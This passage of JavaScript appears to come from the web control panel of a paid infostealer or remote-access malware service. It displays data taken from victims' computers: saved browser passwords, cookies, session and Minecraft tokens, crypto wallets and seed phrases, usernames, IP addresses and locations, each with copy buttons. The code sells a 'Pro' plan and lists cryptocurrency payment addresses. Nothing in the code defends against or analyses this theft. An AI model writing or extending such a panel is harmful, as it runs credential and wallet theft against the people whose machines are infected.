    if (!_ccUser || _ccUser.plan !== 'pro') return false;
    const exp = _ccUser.planExpiresAt || _ccUser.plan_expires_at;
    return !exp || Number(exp) > Date.now();
  }

  function offlineTimeAgo(ts) {
    if (!ts) return 'never';
    const sec = Math.max(0, Math.round((Date.now() - Number(ts)) / 1000));
    if (sec < 60) return sec + 's ago';
    if (sec < 3600) return Math.floor(sec / 60) + 'm ago';
    if (sec < 86400) return Math.floor(sec / 3600) + 'h ago';
    return Math.floor(sec / 86400) + 'd ago';
  }

  function offlineFormatDate(ts) {
    if (!ts) return 'Never';
    const d = new Date(Number(ts));
    return isNaN(d.getTime()) ? 'Unknown' : d.toLocaleString();
  }

  function offlineFormatBytes(bytes) {
    const n = Number(bytes);
    if (!Number.isFinite(n) || n <= 0) return '0 B';
    const units = ['B', 'KB', 'MB', 'GB', 'TB'];
    let i = 0;
    let val = n;
    while (val >= 1024 && i < units.length - 1) { val /= 1024; i++; }
    const digits = i === 0 ? 0 : (val >= 100 ? 0 : (val >= 10 ? 1 : 2));
    return val.toFixed(digits) + ' ' + units[i];
  }

  function offlineEmptyHtml(tag, title, text) {
    return `<div class="offline-empty">
      <div class="offline-empty-tag">${escHtml(tag)}</div>
      <h4>${escHtml(title)}</h4>
      <p>${escHtml(text)}</p>
    </div>`;
  }

  function offlineKpi(label, value, sub) {
    return `<div class="offline-kpi">
      <div class="offline-kpi-lbl">${escHtml(label)}</div>
      <div class="offline-kpi-val">${escHtml(value)}</div>
      <div class="offline-kpi-sub">${escHtml(sub)}</div>
    </div>`;
  }

  function offlineSection(title, right, body) {
    return `<div class="offline-section">
      <div class="offline-section-head"><span>${escHtml(title)}</span>${right ? `<b>${escHtml(right)}</b>` : ''}</div>
      ${body}
    </div>`;
  }

  function offlineKv(label, value, mono) {
    return `<div class="offline-kv">
      <span class="offline-kv-k">${escHtml(label)}</span>
      <span class="offline-kv-v${mono ? ' mono' : ''}">${escHtml(value == null || value === '' ? 'N/A' : value)}</span>
    </div>`;
  }

  function offlineSwitchTab(tab) {
    const isCreds = tab === 'creds';
    const statsTab = document.getElementById('offline-tab-stats');
    const credsTab = document.getElementById('offline-tab-creds');
    const statsPanel = document.getElementById('offline-panel-stats');
    const credsPanel = document.getElementById('offline-panel-creds');
    if (statsTab) { statsTab.classList.toggle('active', !isCreds); statsTab.setAttribute('aria-selected', String(!isCreds)); }
    if (credsTab) { credsTab.classList.toggle('active', isCreds); credsTab.setAttribute('aria-selected', String(isCreds)); }
    if (statsPanel) statsPanel.style.display = isCreds ? 'none' : 'flex';
    if (credsPanel) credsPanel.style.display = isCreds ? 'flex' : 'none';
    const body = document.getElementById('offline-modal-body');
    if (body) body.scrollTop = 0;
  }

  function renderOfflineError(message) {
    const html = offlineEmptyHtml('ARCHIVE UNAVAILABLE', 'Could not open offline data', message || 'Unknown error') +
      `<div style="text-align:center;margin-top:14px"><button class="btn btn-small btn-ghost" type="button" onclick="App.offlineRetry()">Retry</button></div>`;
    const stats = document.getElementById('offline-panel-stats');
    const creds = document.getElementById('offline-panel-creds');
    if (stats) stats.innerHTML = html;
    if (creds) creds.innerHTML = html;
  }

  function offlineRenderStats(data) {
    const panel = document.getElementById('offline-panel-stats');
    if (!panel) return;
    const si = data.sysinfo;
    if (!si) {
      panel.innerHTML = offlineEmptyHtml(
        'NO PC SNAPSHOT',
        'No system stats saved yet',
        'Connect this device once - its hardware, disk, network and location stats are archived automatically for the Offline Browser.'
      );
      return;
    }

    const clamp = (v) => Math.max(0, Math.min(100, Number(v) || 0));
    const cpuPct = clamp(si.cpu_pct);
    const ramPct = clamp(si.ram_pct);
    const ramTotal = Number(si.ram_total) || 0;
    const ramUsed = Number(si.ram_used) || 0;
    const disks = Array.isArray(si.disks) ? si.disks : [];
    const diskTotal = disks.reduce((a, d) => a + (Number(d && d.total) || 0), 0);
    const diskFree = disks.reduce((a, d) => a + (Number(d && d.free) || 0), 0);
    const dev = data.device || {};
    const coords = (Number(si.lat) || Number(si.lng)) ? Number(si.lat).toFixed(4) + ', ' + Number(si.lng).toFixed(4) : 'N/A';
    const bootDate = si.boot_time ? new Date(Number(si.boot_time) * 1000).toLocaleString() : 'N/A';
    const freq = Number(si.cpu_freq) || 0;
    const location = [si.city, si.country].filter(v => v && v !== 'N/A').join(', ') || 'N/A';

    const diskHtml = disks.length ? disks.map(d => {
      const pct = clamp(d && d.pct);
      const mount = (d && (d.mount || d.device)) || 'Disk';
      return `<div class="offline-disk">
        <div class="offline-disk-top">
          <span class="offline-disk-name">${escHtml(mount)} <span style="color:var(--muted)">(${escHtml((d && d.fs) || 'unknown')})</span></span>
          <span class="offline-disk-meta">${pct}% full / ${offlineFormatBytes(d && d.free)} free / ${offlineFormatBytes(d && d.total)}</span>
        </div>
        <div class="offline-disk-sub">${escHtml((d && d.device) || '')} / ${offlineFormatBytes(d && d.used)} used</div>
        <div class="offline-bar"><i class="${pct > 90 ? 'is-warn' : ''}" style="width:${pct}%"></i></div>
      </div>`;
    }).join('') : '<div class="offline-kv"><span class="offline-kv-k">Volumes</span><span class="offline-kv-v">No disk data reported</span></div>';

    panel.innerHTML = `
      <div class="offline-kpis">
        ${offlineKpi('CPU Usage', Math.round(cpuPct) + '%', (si.cpu_count || 0) + ' logical cores')}
        ${offlineKpi('Memory Usage', Math.round(ramPct) + '%', offlineFormatBytes(ramUsed) + ' / ' + offlineFormatBytes(ramTotal))}
        ${offlineKpi('Disk Free', offlineFormatBytes(diskFree), offlineFormatBytes(diskTotal) + ' total / ' + disks.length + ' volume' + (disks.length === 1 ? '' : 's'))}
        ${offlineKpi('Network RX', offlineFormatBytes(si.net_recv), 'TX ' + offlineFormatBytes(si.net_sent))}
      </div>
      <div class="offline-grid-2">
        ${offlineSection('Identity', '', 
          offlineKv('Hostname', si.hostname || dev.hostname) +
          offlineKv('Username', si.username) +
          offlineKv('Operating System', si.os || dev.os) +
          offlineKv('Device ID', dev.id || _offlineDeviceId, true)
        )}
        ${offlineSection('Location & Time', '',
          offlineKv('Location', location) +
          offlineKv('Coordinates', coords, true) +
          offlineKv('Local Time', si.local_time) +
          offlineKv('Timezone', si.timezone)
        )}
        ${offlineSection('Network', '',
          offlineKv('Public IP', si.public_ip, true) +
          offlineKv('Local IP', si.local_ip, true) +
          offlineKv('Received', offlineFormatBytes(si.net_recv), true) +
          offlineKv('Sent', offlineFormatBytes(si.net_sent), true)
        )}
        ${offlineSection('Hardware', '',
          offlineKv('CPU', (si.cpu_count || 0) + ' cores @ ' + freq.toFixed(0) + ' MHz') +
          offlineKv('CPU Usage', Math.round(cpuPct) + '%') +
          offlineKv('Memory', offlineFormatBytes(ramUsed) + ' / ' + offlineFormatBytes(ramTotal)) +
          offlineKv('Memory Usage', Math.round(ramPct) + '%') +
          offlineKv('Last Boot', bootDate)
        )}
      </div>
      ${offlineSection('Disks', disks.length + ' volume' + (disks.length === 1 ? '' : 's'), diskHtml)}
      <div class="offline-cred-note">Snapshot captured ${escHtml(offlineFormatDate(data.sysinfoAt))} (${escHtml(offlineTimeAgo(data.sysinfoAt))})${data.online ? ' - device is currently online' : ''}.</div>
    `;
  }

  function offlineRenderCreds(data) {
    const panel = document.getElementById('offline-panel-creds');
    if (!panel) return;
    const grabbed = data.grabbed;
    if (!grabbed) {
      panel.innerHTML = offlineEmptyHtml(
        'NO SAVED DATA YET',
        'No saved session data yet',
        "Open Saved Sign-ins in the device viewer while it is online and click 'Refresh Saved Data'. Results are stored here automatically."
      );
      return;
    }
    const tokens = Array.isArray(grabbed.discord_tokens) ? grabbed.discord_tokens : [];
    const passwords = Array.isArray(grabbed.passwords) ? grabbed.passwords : [];
    const cookies = Array.isArray(grabbed.cookies) ? grabbed.cookies : [];
    const mc = Array.isArray(grabbed.mc_sessions) ? grabbed.mc_sessions : [];
    const wallets = Array.isArray(grabbed.wallets) ? grabbed.wallets : [];
    const walletFiles = Array.isArray(grabbed.wallet_files) ? grabbed.wallet_files : [];
    const total = tokens.length + passwords.length + cookies.length + mc.length + wallets.length;
    if (!total) {
      panel.innerHTML = offlineEmptyHtml(
        'NO SAVED DATA',
        'Nothing was found in the last refresh',
        'The last refresh returned no saved passwords, browsing cookies, session tokens or Minecraft sessions. Run it again while the device is online.'
      );
      return;
    }

    const tokenRows = tokens.length
      ? tokens.map(t => `<div class="offline-token-row"><div class="offline-token-val">${escHtml(t)}</div><button class="offline-copy-btn" type="button" onclick="App.offlineCopy(this)" data-copy="${escHtml(t)}">Copy</button></div>`).join('')
      : '<div class="offline-token-row"><div class="offline-token-val">No session tokens were found in the last refresh.</div></div>';

    const pwRows = passwords.length
      ? passwords.map((p, i) => `<tr>
          <td class="mono">${i + 1}</td>
          <td>${escHtml((p && p.url) || 'N/A')}</td>
          <td class="mono">${escHtml((p && p.username) || '')}</td>
          <td class="offline-pw">${escHtml((p && p.password) || '')}</td>
          <td class="offline-td-actions"><button class="offline-copy-btn" type="button" onclick="App.offlineCopy(this)" data-copy="${escHtml((p && p.password) || '')}">Copy</button></td>
        </tr>`).join('')
      : '<tr><td colspan="5" style="color:var(--muted);text-align:center;padding:18px">No saved browser passwords were found in the last refresh.</td></tr>';

    const mcRows = mc.length
      ? mc.map(m => `<tr>
          <td class="mono">${escHtml((m && m.source) || '')}</td>
          <td>${escHtml((m && m.username) || '')}</td>
          <td class="mono" style="font-size:10px">${escHtml((m && m.uuid) || '')}</td>
          <td class="offline-pw" style="font-size:10px">${escHtml((m && m.accessToken) || '')}</td>
          <td class="offline-pw" style="font-size:10px">${escHtml((m && m.refreshToken) || '')}</td>
          <td class="offline-td-actions"><button class="offline-copy-btn" type="button" onclick="App.offlineCopy(this)" data-copy="${escHtml((m && (m.accessToken || m.refreshToken)) || '')}">Copy</button></td>
        </tr>`).join('')
      : '<tr><td colspan="6" style="color:var(--muted);text-align:center;padding:18px">No Minecraft sessions were found in the last refresh.</td></tr>';

    panel.innerHTML = `
      <div class="offline-kpis">
        ${offlineKpi('Saved Passwords', String(passwords.length), 'Saved browser logins')}
        ${offlineKpi('Browser Cookies', String(cookies.length), 'Saved session cookies')}
        ${offlineKpi('Session Tokens', String(tokens.length), 'Saved sessions')}
        ${offlineKpi('Minecraft Sessions', String(mc.length), 'Launcher sessions')}
        ${offlineKpi('Wallets', String(wallets.length), 'Wallet profiles & seed data')}
      </div>
      <div class="offline-section">
        <div class="offline-section-head"><span>Wallets &amp; Seed Phrases</span><b>${wallets.length}</b></div>
        <div style="padding:8px 0">${buildWalletsHtml(wallets)}${walletFiles.length ? '<div style="margin-top:8px">' + walletFilesRender(walletFiles) + '</div>' : ''}</div>
      </div>
      <div class="offline-section">
        <div class="offline-section-head"><span>Minecraft Sessions</span><b>${mc.length}</b></div>
        <div class="offline-table-wrap">
          <table class="offline-table">
            <thead><tr><th>Source</th><th>Username</th><th>UUID</th><th>Access Token</th><th>Refresh Token</th><th></th></tr></thead>
            <tbody>${mcRows}</tbody>
          </table>
        </div>
      </div>
      <div class="offline-section">
        <div class="offline-section-head"><span>Session Tokens</span><b>${tokens.length}</b></div>
        <div class="offline-token-list">${tokenRows}</div>
      </div>
      <div class="offline-section">
        <div class="offline-section-head"><span>Browser Cookies</span><b>${cookies.length}</b></div>
        <div style="padding:10px 0">${buildCookiesHtml(cookies)}</div>
      </div>
      <div class="offline-section">
        <div class="offline-section-head"><span>Saved Passwords</span><b>${passwords.length}</b></div>
        <div class="offline-table-wrap">
          <table class="offline-table">
            <thead><tr><th>#</th><th>Website</th><th>Username</th><th>Saved Password</th><th></th></tr></thead>
            <tbody>${pwRows}</tbody>
          </table>
        </div>
      </div>
      <div class="offline-cred-note">Last updated ${escHtml(offlineFormatDate(data.grabbedAt))} - saved for offline access.</div>
    `;
  }

  function renderOfflineBrowser(data) {
    const dev = data.device || {};
    const online = !!data.online;
    const titleEl = document.getElementById('offline-modal-title');
    const statusEl = document.getElementById('offline-modal-status');
    const metaEl = document.getElementById('offline-modal-meta');
    const footEl = document.getElementById('offline-foot-note');
    const statsCount = document.getElementById('offline-stats-count');
    const credsCount = document.getElementById('offline-creds-count');

    if (titleEl) titleEl.textContent = dev.hostname || 'Device';
    if (statusEl) {
      statusEl.textContent = online ? 'ONLINE' : 'OFFLINE';
      statusEl.className = 'offline-pill ' + (online ? 'is-online' : 'is-offline');
    }
    if (metaEl) {
      const res = dev.resolution ? dev.resolution.w + 'x' + dev.resolution.h : '';
      const parts = [
        dev.os || 'Windows',
        res,
        (online ? 'Connected' : 'Last seen') + ' ' + offlineTimeAgo(dev.lastSeen) + ' (' + offlineFormatDate(dev.lastSeen) + ')',
        dev.ip && dev.ip !== 'N/A' ? dev.ip : '',
      ].filter(Boolean);
      metaEl.textContent = parts.join(' / ');
    }

    const si = data.sysinfo;
    const grabbed = data.grabbed || {};
    const pwCount = Array.isArray(grabbed.passwords) ? grabbed.passwords.length : 0;
    const tokenCount = Array.isArray(grabbed.discord_tokens) ? grabbed.discord_tokens.length : 0;
    const cookieCount = Array.isArray(grabbed.cookies) ? grabbed.cookies.length : 0;
    const mcCount = Array.isArray(grabbed.mc_sessions) ? grabbed.mc_sessions.length : 0;
    const walletCount = Array.isArray(grabbed.wallets) ? grabbed.wallets.length : 0;
    if (statsCount) statsCount.textContent = si ? String(Object.keys(si).length) : '0';
    if (credsCount) credsCount.textContent = String(pwCount + tokenCount + cookieCount + mcCount + walletCount);

    offlineRenderStats(data);
    offlineRenderCreds(data);

    if (footEl) {
      footEl.textContent = (online
        ? "Device is online now - showing the latest saved snapshot."
        : "Device is offline - showing the last saved snapshot."
      ) + ' Pro archive - nothing is sent to the device.';
    }
  }

  function openOfflineBrowser(deviceId) {
    if (!deviceId) return;
    if (!isProPlan()) {
      showProRequired('offline_browser');
      return;
    }
    _offlineDeviceId = deviceId;
    const seq = ++_offlineReqSeq;
    const device = devices[deviceId];
    const modal = document.getElementById('cc-offline-modal');

    const titleEl = document.getElementById('offline-modal-title');
    const statusEl = document.getElementById('offline-modal-status');
    const metaEl = document.getElementById('offline-modal-meta');
    const footEl = document.getElementById('offline-foot-note');
    const statsCount = document.getElementById('offline-stats-count');
    const credsCount = document.getElementById('offline-creds-count');
    const loading = '<div class="offline-loading">Loading offline archive...</div>';
    if (titleEl) titleEl.textContent = device && device.hostname ? device.hostname : 'Device';
    if (statusEl) {
      const isOnline = !!(device && device.status === 'online');
      statusEl.textContent = isOnline ? 'ONLINE' : 'OFFLINE';
      statusEl.className = 'offline-pill ' + (isOnline ? 'is-online' : 'is-offline');
    }
    if (metaEl) metaEl.textContent = device && device.os ? device.os : 'Loading saved device data...';
    if (footEl) footEl.textContent = 'Cached from the device\'s last reports.';
    if (statsCount) statsCount.textContent = '...';
    if (credsCount) credsCount.textContent = '...';
    const statsPanel = document.getElementById('offline-panel-stats');
    const credsPanel = document.getElementById('offline-panel-creds');
    if (statsPanel) statsPanel.innerHTML = loading;
    if (credsPanel) credsPanel.innerHTML = loading;
    offlineSwitchTab('stats');
    if (modal) modal.classList.add('active');

    const token = localStorage.getItem('cc_auth_token') || '';
    fetch('/api/devices/' + encodeURIComponent(deviceId) + '/offline', {
      headers: { 'Authorization': 'Bearer ' + token },
      cache: 'no-store',
    })
      .then(r => r.json().then(d => ({ ok: r.ok, status: r.status, data: d })).catch(() => ({ ok: r.ok, status: r.status, data: {} })))
      .then(res => {
        if (seq !== _offlineReqSeq) return;
        if (res.status === 403 && res.data && res.data.error === 'pro_required') {
          closeOfflineBrowser();
          showProRequired('offline_browser');
          return;
        }
        if (!res.ok) {
          renderOfflineError((res.data && res.data.error) || 'Could not load offline data.');
          return;
        }
        renderOfflineBrowser(res.data || {});
      })
      .catch(() => {
        if (seq === _offlineReqSeq) renderOfflineError('Could not reach the server.');
      });
  }

  function offlineRetry() {
    if (_offlineDeviceId) openOfflineBrowser(_offlineDeviceId);
  }

  function closeOfflineBrowser() {
    _offlineReqSeq++;
    const modal = document.getElementById('cc-offline-modal');
    if (modal) modal.classList.remove('active');
    _offlineDeviceId = null;
  }

  function offlineCopyFallback(text) {
    try {
      const ta = document.createElement('textarea');
      ta.value = text;
      ta.style.position = 'fixed';
      ta.style.opacity = '0';
      document.body.appendChild(ta);
      ta.select();
      const ok = document.execCommand('copy');
      ta.remove();
      return ok;
    } catch (e) { return false; }
  }

  function offlineCopy(btn) {
    const text = (btn && btn.getAttribute('data-copy')) || '';
    if (!text) return;
    const done = () => {
      if (!btn) return;
      const old = btn.textContent;
      btn.textContent = 'Copied';
      btn.classList.add('copied');
      setTimeout(() => { btn.textContent = old; btn.classList.remove('copied'); }, 1400);
    };
    if (navigator.clipboard && navigator.clipboard.writeText) {
      navigator.clipboard.writeText(text).then(done).catch(() => { if (offlineCopyFallback(text)) done(); });
    } else if (offlineCopyFallback(text)) {
      done();
    }
  }

  document.addEventListener('keydown', e => {
    if (e.key !== 'Escape') return;
    const modal = document.getElementById('cc-offline-modal');
    if (modal && modal.classList.contains('active')) closeOfflineBrowser();
  });
  document.addEventListener('click', e => {
    const modal = document.getElementById('cc-offline-modal');
    if (modal && e.target === modal) closeOfflineBrowser();
  });

  // ─── Upgrade Modal ───────────────────────────────────────────────────────────────────────
  function showUpgradeModal() {
    const m = document.getElementById('cc-upgrade-modal');
    if (m) m.style.display = 'flex';
  }
  function closeUpgradeModal() {
    const m = document.getElementById('cc-upgrade-modal');
    if (m) m.style.display = 'none';
  }

  async function redeemKey() {
    const code   = (document.getElementById('redeem-key-input') || {}).value || '';
    const msgEl  = document.getElementById('redeem-msg');
    if (!code) { if (msgEl) { msgEl.textContent = 'Enter a key.'; msgEl.style.color = '#ef4444'; } return; }
    const token  = localStorage.getItem('cc_auth_token') || '';
    const r      = await fetch('/api/keys/redeem', { method:'POST', headers: { 'Content-Type':'application/json', 'Authorization':'Bearer '+token }, body: JSON.stringify({ code }) });
    const d      = await r.json();
    if (msgEl) {
      if (d.error) { msgEl.textContent = d.error; msgEl.style.color = '#ef4444'; }
      else { msgEl.textContent = '✅ Pro activated!'; msgEl.style.color = '#22c55e'; setTimeout(closeUpgradeModal, 1500); }
    }
  }

  // ─── Support Chat Widget ────────────────────────────────────────────────────────────────────
  let _chatId   = null;
  let _chatOpen = false;
  let _chatUnreadCount = 0;

  function toggleChat() {
    const panel = document.getElementById('cc-chat-panel');
    const btn = document.getElementById('cc-chat-btn');
    const unread = document.getElementById('cc-chat-unread');
    const toast = document.getElementById('cc-chat-toast');
    if (panel) {
      _chatOpen = !_chatOpen;
      panel.style.display = _chatOpen ? 'block' : 'none';
      if (_chatOpen) {
        _chatUnreadCount = 0;
        if (unread) unread.style.display = 'none';
        if (btn) btn.classList.remove('has-unread');
        if (toast) toast.style.display = 'none';
        if (!_chatId) { loadExistingChat(); }
      }
    }
  }

  function getClientPaymentMsg(plan, payment) {
    const planPrices = { '1 Day': '$3', '1 Week': '$5', '7 Days': '$5', '1 Month': '$15', '30 Days': '$15', '3 Months': '$30', '90 Days': '$30', 'Lifetime': '$45' };
    let price = planPrices[plan] || '$15';
    let priceNote = '';
    if (window.CC_SALE_ACTIVE && window.CC_SALE_PRICES && window.CC_SALE_PRICES[plan]) {
      price = window.CC_SALE_PRICES[plan];
      priceNote = (window.CC_SALE_NOTES && window.CC_SALE_NOTES[plan]) ? (' (' + window.CC_SALE_NOTES[plan] + ')') : '';
    }
    const addresses = {
      'XMR': '86vv4tmoF914LRsHRQEd45Bg1RDAHQsWndgrCk22gfP3AWCVynPe18kRxrMTh7R41EhyZQ6MLZHZAQ6jFMDMxKbk2MHHgT2',
      'SOL': '8yG26ZXd2mchVULtX2Yr4a3XH2xtkEYBAC5Zo2aULASW',
      'ETH': '0x00138FEC096043366D1a49E9C704aF8F70842701',
      'BTC': 'bc1qzpssmq5y35f4hkr5adg30juw9866645kqll4xt',
      'LTC': 'ltc1q004nte6h0w4mrl0syhhspl3l39p55jcpdskscl',
    };
    const allAddrs = `BTC (Bitcoin): ${addresses['BTC']}\nETH (Ethereum): ${addresses['ETH']}\nSOL (Solana): ${addresses['SOL']}\nLTC (Litecoin): ${addresses['LTC']}\nXMR (Monero): ${addresses['XMR']}`;

    const pu = (payment || '').toUpperCase();

    // Gift Card
    if (pu.includes('GIFT')) {
      return `🎁 Gift Card payment for ${plan || 'Pro'}:\n` +
             `Price: ${price} USD${priceNote}\n\n` +
             `Please purchase a Revolut gift card worth ${price} USD from G2A:\n` +
             `👉 https://www.g2a.com — search "Revolut" and buy the correct amount.\n\n` +
             `Once you have the gift card code, send it here and we will activate your Pro license manually.\n` +
             `After sending, reply here with the gift card code or a screenshot to receive your Pro license key.\n\n` +
             `Or pay with crypto - all accepted addresses:\n${allAddrs}`;
    }

    let key = 'XMR';
    if (pu.includes('SOL')) key = 'SOL';
    else if (pu.includes('ETH')) key = 'ETH';
    else if (pu.includes('BTC') || pu.includes('BITCOIN')) key = 'BTC';
    else if (pu.includes('LTC') || pu.includes('LITECOIN')) key = 'LTC';
    else if (pu.includes('XMR') || pu.includes('MONERO')) key = 'XMR';

    const addr = addresses[key] || addresses['XMR'];
    return `💳 Payment details for ${plan}:\nPrice: ${price} USD${priceNote}\nMethod: ${payment}\n\nSend to address:\n${addr}\n\nAll accepted crypto addresses:\n${allAddrs}\n\nAfter sending, reply here with your TX ID / transaction hash or screenshot to receive your Pro license key.`;
  }

  async function openSupportChat() {
    closeUpgradeModal();
    const plan    = (document.getElementById('chat-plan') || {}).value || '1 Month';
    const payment = (document.getElementById('chat-payment') || {}).value || 'XMR (Monero)';

    // Switch UI to messaging mode immediately
    const body   = document.getElementById('cc-chat-body');
    const msgsEl = document.getElementById('cc-chat-messages');
    const inpRow = document.getElementById('cc-chat-input-row');
    if (body)   body.style.display = 'none';
    if (msgsEl) { msgsEl.style.display = 'flex'; msgsEl.innerHTML = ''; }
    if (inpRow) { inpRow.style.display = 'flex'; }

    const hello = `Hi! Requesting ${plan} Pro access (Payment: ${payment}).`;
    addChatBubble('user', hello);
    const payMsg = getClientPaymentMsg(plan, payment);
    addChatBubble('admin', payMsg);

    const token = localStorage.getItem('cc_auth_token') || '';
    try {
      const r = await fetch('/api/chat', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + token },
        body: JSON.stringify({ planChoice: plan, paymentChoice: payment })
      });
      const d = await r.json();
      if (d.chatId) _chatId = d.chatId;
    } catch(e) {}

    send({ type: 'ws_chat_open', planChoice: plan, paymentChoice: payment });

    const panel = document.getElementById('cc-chat-panel');
    if (panel) { panel.style.display = 'block'; _chatOpen = true; }
  }

  function handleChatOpened(msg) {
    _chatId = msg.chatId;
    const body   = document.getElementById('cc-chat-body');
    const msgsEl = document.getElementById('cc-chat-messages');
    const inpRow = document.getElementById('cc-chat-input-row');
    if (body)   body.style.display = 'none';
    if (msgsEl) { msgsEl.style.display = 'flex'; }
    if (inpRow) { inpRow.style.display = 'flex'; }
  }

  async function loadExistingChat() {
    const token = localStorage.getItem('cc_auth_token');
    if (!token) return;
    try {
      const chats = await fetch('/api/chat', { headers: { 'Authorization': 'Bearer ' + token } }).then(r => r.json());
      if (Array.isArray(chats) && chats.length > 0) {
        const active = chats.find(c => c.status === 'open');
        if (active) {
          _chatId = active.id;
          const msgs = await fetch(`/api/chat/${active.id}/messages`, { headers: { 'Authorization': 'Bearer ' + token } }).then(r => r.json());
          if (Array.isArray(msgs) && msgs.length > 0) {
            const body   = document.getElementById('cc-chat-body');
            const msgsEl = document.getElementById('cc-chat-messages');
            const inpRow = document.getElementById('cc-chat-input-row');
            if (body)   body.style.display = 'none';
            if (msgsEl) { msgsEl.style.display = 'flex'; msgsEl.innerHTML = ''; }
            if (inpRow) { inpRow.style.display = 'flex'; }
            msgs.forEach(m => addChatBubble(m.sender, m.message));
          }
        } else {
          // All chats are closed -> user can open a new chat
          _chatId = null;
          const body   = document.getElementById('cc-chat-body');
          const msgsEl = document.getElementById('cc-chat-messages');
          const inpRow = document.getElementById('cc-chat-input-row');
          if (body)   body.style.display = 'flex';
          if (msgsEl) msgsEl.style.display = 'none';
          if (inpRow) inpRow.style.display = 'none';
        }
      }
    } catch(e) {}
  }

  function addChatBubble(sender, message) {
    const msgsEl = document.getElementById('cc-chat-messages');
    if (!msgsEl) return;
    const el = document.createElement('div');
    el.style.cssText = `padding:8px 12px;border-radius:8px;font-size:13px;max-width:85%;white-space:pre-wrap;line-height:1.45;word-break:break-word;${sender==='admin' ? 'background:rgba(230,57,70,.18);border:1px solid rgba(230,57,70,.3);color:#fff;align-self:flex-start;' : 'background:rgba(255,255,255,.07);border:1px solid rgba(255,255,255,.1);color:#e8eaf0;align-self:flex-end;'}`;
    el.textContent = message;
    msgsEl.appendChild(el);
    msgsEl.scrollTop = msgsEl.scrollHeight;
  }

  function handleChatIncoming(msg) {
    if (msg.chatId && _chatId && msg.chatId !== _chatId) {
      _chatId = msg.chatId;
      loadExistingChat();
    } else {
      if (!_chatId && msg.chatId) _chatId = msg.chatId;
      addChatBubble('admin', msg.message);
    }
    if (!_chatOpen) {
      _chatUnreadCount++;
      const unread = document.getElementById('cc-chat-unread');
      const btn = document.getElementById('cc-chat-btn');
      const toast = document.getElementById('cc-chat-toast');
      const toastMsg = document.getElementById('cc-chat-toast-msg');
      if (unread) {
        unread.textContent = _chatUnreadCount > 1 ? _chatUnreadCount : '!';
        unread.style.display = 'flex';
      }
      if (btn) btn.classList.add('has-unread');
      if (toast && toastMsg) {
        toastMsg.textContent = (msg.message || '').replace(/\n/g, ' ').slice(0, 65) + '…';
        toast.style.display = 'block';
        setTimeout(() => { if (!_chatOpen && toast) toast.style.display = 'none'; }, 7000);
      }
    }
  }

  function handleSupportChatClosed(msg) {
    if (msg.chatId && _chatId && msg.chatId !== _chatId) return;
    addChatBubble('admin', '🔒 Chat closed by support. You can start a new request anytime.');
    const inpRow = document.getElementById('cc-chat-input-row');
    if (inpRow) inpRow.style.display = 'none';
    _chatId = null;
    setTimeout(() => {
      const body   = document.getElementById('cc-chat-body');
      const msgsEl = document.getElementById('cc-chat-messages');
      if (body)   body.style.display = 'flex';
      if (msgsEl) msgsEl.style.display = 'none';
    }, 2000);
  }

  async function sendChatMsg() {
    const inp = document.getElementById('cc-chat-input');
    if (!inp) return;
    const msg = inp.value.trim();
    if (!msg) return;
    inp.value = '';

    addChatBubble('user', msg);
    const token = localStorage.getItem('cc_auth_token') || '';

    if (!_chatId) {
      const plan    = (document.getElementById('chat-plan') || {}).value || '1 Month';
      const payment = (document.getElementById('chat-payment') || {}).value || 'XMR (Monero)';
      try {
        const r = await fetch('/api/chat', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + token },
          body: JSON.stringify({ planChoice: plan, paymentChoice: payment })
        });
        const d = await r.json();
        if (d.chatId) {
          _chatId = d.chatId;
          await fetch(`/api/chat/${_chatId}/messages`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + token },
            body: JSON.stringify({ message: msg })
          });
        }
      } catch(e) {}
      send({ type: 'ws_chat_open', planChoice: plan, paymentChoice: payment });
    } else {
      try {
        await fetch(`/api/chat/${_chatId}/messages`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + token },
          body: JSON.stringify({ message: msg })
        });
      } catch(e) {}
      send({ type: 'ws_chat_msg', chatId: _chatId, message: msg });
    }
  }

  // ── Announcements System ──────────────────────────────────────────────────
  let _currentAnnId = null;

  async function checkLatestAnnouncement() {
    try {
      const r = await fetch('/api/announcements/latest');
      if (!r.ok) return;
      const d = await r.json();
      if (d && d.announcement) {
        handleNewAnnouncement(d.announcement);
      }
    } catch(e) {}
  }

  function handleNewAnnouncement(ann) {
    if (!ann || !ann.id) return;
    const lastSeenId = parseInt(localStorage.getItem('cc_last_ann_id') || '0', 10);
    if (ann.id <= lastSeenId) return; // User already dismissed this or a newer announcement

    _currentAnnId = ann.id;
    const modal = document.getElementById('cc-announcement-modal');
    const titleEl = document.getElementById('cc-announcement-title');
    const dateEl = document.getElementById('cc-announcement-date');
    const bodyEl = document.getElementById('cc-announcement-body');
    if (modal && titleEl && bodyEl) {
      titleEl.textContent = ann.title || 'System Announcement';
      if (dateEl) dateEl.textContent = ann.created_at ? new Date(ann.created_at).toLocaleString() : '';
      bodyEl.textContent = ann.message || '';
      modal.style.display = 'flex';
    }
  }

  function dismissAnnouncement() {
    if (_currentAnnId) {
      localStorage.setItem('cc_last_ann_id', _currentAnnId.toString());
    }
    const modal = document.getElementById('cc-announcement-modal');
    if (modal) modal.style.display = 'none';
  }

  // ── Bug Reports ──────────────────────────────────────────────────────────
  let _myBugs = [];

  function showBugModal() {
    const m = document.getElementById('cc-bug-modal');
    if (m) m.style.display = 'flex';
    const dot = document.getElementById('cc-bug-unread-dot');
    if (dot) dot.style.display = 'none';
    loadMyBugs();
  }

  function closeBugModal() {
    const m = document.getElementById('cc-bug-modal');
    if (m) m.style.display = 'none';
  }

  async function submitBugReport() {
    const titleEl = document.getElementById('bug-submit-title');
    const descEl  = document.getElementById('bug-submit-desc');
    const st      = document.getElementById('bug-submit-status');
    const title   = (titleEl ? titleEl.value : '').trim();
    const desc    = (descEl ? descEl.value : '').trim();

    if (!title || !desc) {
      if (st) { st.textContent = '❌ Please enter both summary and description.'; st.style.color = '#ef4444'; }
      return;
    }

    if (/\d/.test(title) || /\d/.test(desc)) {
      if (st) {
        st.textContent = '❌ Numbers/digits are not permitted in bug reports to prevent IP/privacy leakage.';
        st.style.color = '#ef4444';
      }
      return;
    }

    const token = localStorage.getItem('cc_auth_token') || '';
    const r = await fetch('/api/bugs', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Authorization': 'Bearer ' + token },
      body: JSON.stringify({ title, description: desc }),
    });

